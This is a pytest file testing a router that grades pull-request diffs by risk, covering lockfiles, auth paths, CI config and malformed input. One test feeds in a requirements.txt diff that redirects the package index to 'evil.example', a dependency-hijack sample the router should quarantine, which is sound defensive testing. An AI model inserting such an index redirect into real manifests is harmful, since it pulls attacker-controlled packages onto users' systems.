import os
import sys

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))
from gate.router import classify_path, map_tests, route_query  # noqa: E402

ROOT = os.path.join(os.path.dirname(__file__), "..")


def _fx(*parts):
    with open(os.path.join(ROOT, *parts), encoding="utf-8", newline="") as f:
        return f.read()


@pytest.fixture(autouse=True)
def _offline_rerank(monkeypatch):
    """Never reach live SIE from router tests: swap in the local exemplar seam."""
    import gate.router as r
    monkeypatch.setattr(
        r, "rerank_hint",
        lambda q, c, rules: {**r.exemplar_hint(q, list(c), path=os.devnull), "metering": []})


def _route(diff):
    return route_query(diff, [], files={"patch.py": diff})


def test_fixture_16802_is_low_risk_fast():
    p = _route(_fx("fixtures", "prs", "fastapi-16802-clean.diff"))
    assert p.route == "fast" and "touches_lockfile" in p.reasons and p.tests_to_run == []


def test_fixture_16849_lockfile_manifest_only_fast():
    p = _route(_fx("fixtures", "prs", "fastapi-16849-dependabot-trimmed.diff"))
    assert p.route == "fast"
    assert set(p.reasons) == {"low_risk_paths_only", "touches_lockfile", "touches_manifest"}


def test_fixture_11560_auth_surface_maps_security_tests():
    p = _route(_fx("fixtures", "prs", "fastapi-11560-risky.diff"))
    assert p.route == "quarantine" and "auth_surface_changed" in p.reasons
    assert "tests/test_security_oauth2*.py" in p.tests_to_run
    assert "tests/test_security_oauth2_client_credentials.py" in p.tests_to_run
    assert p.top_intent in p.tests_to_run


def test_fixture_cart_stays_yellow_eligible_quarantine():
    p = _route(_fx("fixtures", "cart", "change.diff"))
    assert p.route == "quarantine" and p.reasons == ["source_changed_without_tests"]
    assert p.tests_to_run == ["tests/test_cart*.py"]


def test_injected_replay_quarantines_on_ci_surface():
    p = _route(_fx("fixtures", "prs", "INJECTED-synthetic-fastapi-16849-replay.diff"))
    assert p.route == "quarantine" and "ci_config_changed" in p.reasons


@pytest.mark.parametrize("text,reason", [
    ("hello world", "input_not_diff_or_python"),
    ("@@ -1 +1 @@\n-a\n+b\n", "diff_unparseable"),
    ("--- a/x\n+++ b/x\n@@ -1,5 +1,5 @@\n a\n", "diff_unparseable"),
])
def test_garbage_quarantines_with_specific_reason(text, reason):
    p = _route(text)
    assert p.route == "quarantine" and p.reasons[0].startswith(reason)


def test_empty_input_quarantines():
    p = route_query("", [], files={})
    assert p.route == "quarantine" and p.reasons == ["empty_input"]


def test_binary_source_and_added_unparseable_python():
    b = "diff --git a/x.so b/x.so\nBinary files a/x.so and b/x.so differ\n"
    assert _route(b).reasons[0] == "binary_file_changed:x.so"
    bad = ("diff --git a/n.py b/n.py\nnew file mode 100644\n--- /dev/null\n+++ b/n.py\n"
           "@@ -0,0 +1,2 @@\n+def (:\n+  oops\n")
    p = _route(bad)
    assert p.route == "quarantine" and "python_unparseable:n.py" in p.reasons


def test_docs_only_and_binary_docs_fast():
    d = ("diff --git a/docs/a.md b/docs/a.md\n--- a/docs/a.md\n+++ b/docs/a.md\n@@ -1 +1 @@\n-a\n+b\n"
         "diff --git a/docs/i.png b/docs/i.png\nBinary files a/docs/i.png and b/docs/i.png differ\n")
    p = _route(d)
    assert p.route == "fast" and p.reasons == ["docs_only"]


def test_manifest_with_index_redirect_quarantines():
    d = ("diff --git a/requirements.txt b/requirements.txt\n--- a/requirements.txt\n"
         "+++ b/requirements.txt\n@@ -1 +1,2 @@\n requests>=2\n+--extra-index-url http://evil.example/simple\n")
    p = _route(d)
    assert p.route == "quarantine" and p.reasons[0].startswith("manifest_source_redirect")


def test_pyproject_non_dependency_change_is_source():
    d = ("diff --git a/pyproject.toml b/pyproject.toml\n--- a/pyproject.toml\n+++ b/pyproject.toml\n"
         "@@ -1,2 +1,2 @@\n-[tool.x]\n+[project.scripts]\n x = 1\n")
    assert _route(d).reasons == ["source_changed_without_tests"]


def test_source_with_tests_routes_allow_offline():
    d = ("diff --git a/app/calc.py b/app/calc.py\n--- a/app/calc.py\n+++ b/app/calc.py\n"
         "@@ -1,2 +1,2 @@ def add(a, b):\n     x = a\n-    return x\n+    return x + b\n"
         "diff --git a/tests/test_calc.py b/tests/test_calc.py\n--- a/tests/test_calc.py\n"
         "+++ b/tests/test_calc.py\n@@ -1 +1,2 @@\n a\n+b\n")
    p = _route(d)
    assert p.route == "allow" and p.reasons == ["source_with_tests"]
    assert p.tests_to_run == ["tests/test_calc*.py", "tests/test_calc.py"]
    assert p.top_intent == "add"


def test_legacy_python_source_path_unchanged():
    src = "def a():\n    b()\n\n\ndef b():\n    return 1\n"
    p = route_query("q", [], files={"m.py": src})
    assert p.route in ("allow", "quarantine") and p.reasons


def test_plan_is_routedecision_with_new_fields():
    from gate.schemas import RouteDecision
    p = _route(_fx("fixtures", "cart", "change.diff"))
    assert isinstance(p, RouteDecision)
    assert isinstance(p.reasons, list) and isinstance(p.tests_to_run, list)
    assert p.metering == [] and isinstance(p.margin, float)


@pytest.mark.parametrize("path,cat", [
    ("fastapi/security/oauth2.py", "auth"), ("src/auth_utils.py", "auth"),
    ("app/crypto/aes.py", "auth"), ("fastapi/routing.py", "source"),
    ("tests/test_security_x.py", "tests"), ("docs/en/index.md", "docs"),
    ("README.md", "docs"), ("uv.lock", "lockfile"), ("package-lock.json", "lockfile"),
    ("requirements-dev.txt", "manifest"), (".github/workflows/ci.yml", "ci"),
    ("authors.py", "source"),
])
def test_classify_path(path, cat):
    assert classify_path(path) == cat


def test_map_tests_inventory_resolution():
    inv = ["tests/test_security_oauth2.py::test_a", "tests/test_other.py::t"]
    assert map_tests(["fastapi/security/oauth2.py"], [], inv) == ["tests/test_security_oauth2.py"]
    assert map_tests(["fastapi/security/__init__.py"], [], None) == ["tests/test_security_*.py"]


def test_served_low_margin_rerank_quarantines_but_never_upgrades(monkeypatch):
    import gate.router as r
    monkeypatch.setattr(r, "rerank_hint", lambda q, c, rules: {
        "top": "add", "margin": 0.01, "served": True, "metering": [{"served_by": "x"}]})
    d = ("diff --git a/app/calc.py b/app/calc.py\n--- a/app/calc.py\n+++ b/app/calc.py\n"
         "@@ -1,2 +1,2 @@ def add(a, b):\n x\n-y\n+z\n"
         "diff --git a/tests/test_calc.py b/tests/test_calc.py\n--- a/tests/test_calc.py\n"
         "+++ b/tests/test_calc.py\n@@ -1 +1,2 @@\n a\n+b\n")
    p = _route(d)
    assert p.route == "quarantine" and "rerank_margin_low" in p.reasons
    assert p.metering == [{"served_by": "x"}]
